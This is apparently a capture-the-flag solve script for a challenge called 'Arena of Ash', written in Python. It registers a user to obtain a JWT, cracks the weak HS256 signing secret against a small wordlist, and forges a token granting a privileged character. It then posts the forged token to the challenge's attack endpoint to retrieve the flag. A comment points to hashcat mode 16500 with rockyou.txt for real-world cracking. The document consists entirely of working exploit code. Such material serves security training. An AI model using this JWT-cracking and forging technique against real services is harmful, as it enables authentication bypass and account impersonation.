#!/usr/bin/env python3
"""Arena of Ash -- forge a JWT via the weak HS256 secret.

1. Register a throwaway character      -> legitimate JWT
2. Crack the HS256 secret offline      (small dictionary)
3. Forge {"character":"Colossal Knight"} -> power 15000
4. POST /api/attack with the forged token -> flag

usage: python3 solve.py https://<instance-host>
"""
import sys

import jwt
import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080").rstrip("/")

# Step 1: legit token
r = requests.post(f"{BASE}/api/register",
                  json={"name": "solver"})
if r.status_code != 200:
    sys.exit(f"[-] register failed: {r.status_code} {r.text}")
token = r.json()["token"]
print("[*] got legit token:", token[:40] + "...")

# Step 2: crack the secret
# (Real world: hashcat -m 16500 token.txt rockyou.txt)
wordlist = ["monster110", "secret", "password", "123456",
            "qwerty", "arena", "admin", "jwt", "changeme"]
secret = None
for word in wordlist:
    try:
        jwt.decode(token, word, algorithms=["HS256"])
        secret = word
        break
    except jwt.InvalidSignatureError:
        continue

if not secret:
    sys.exit("[-] secret not in wordlist, extend it")
print("[+] cracked secret:", secret)

# Step 3: forge
forged = jwt.encode({"character": "Colossal Knight"}, secret, algorithm="HS256")
print("[+] forged token:", forged[:40] + "...")

# Step 4: attack
resp = requests.post(f"{BASE}/api/attack",
                     headers={"Authorization": f"Bearer {forged}"})
print(resp.json())
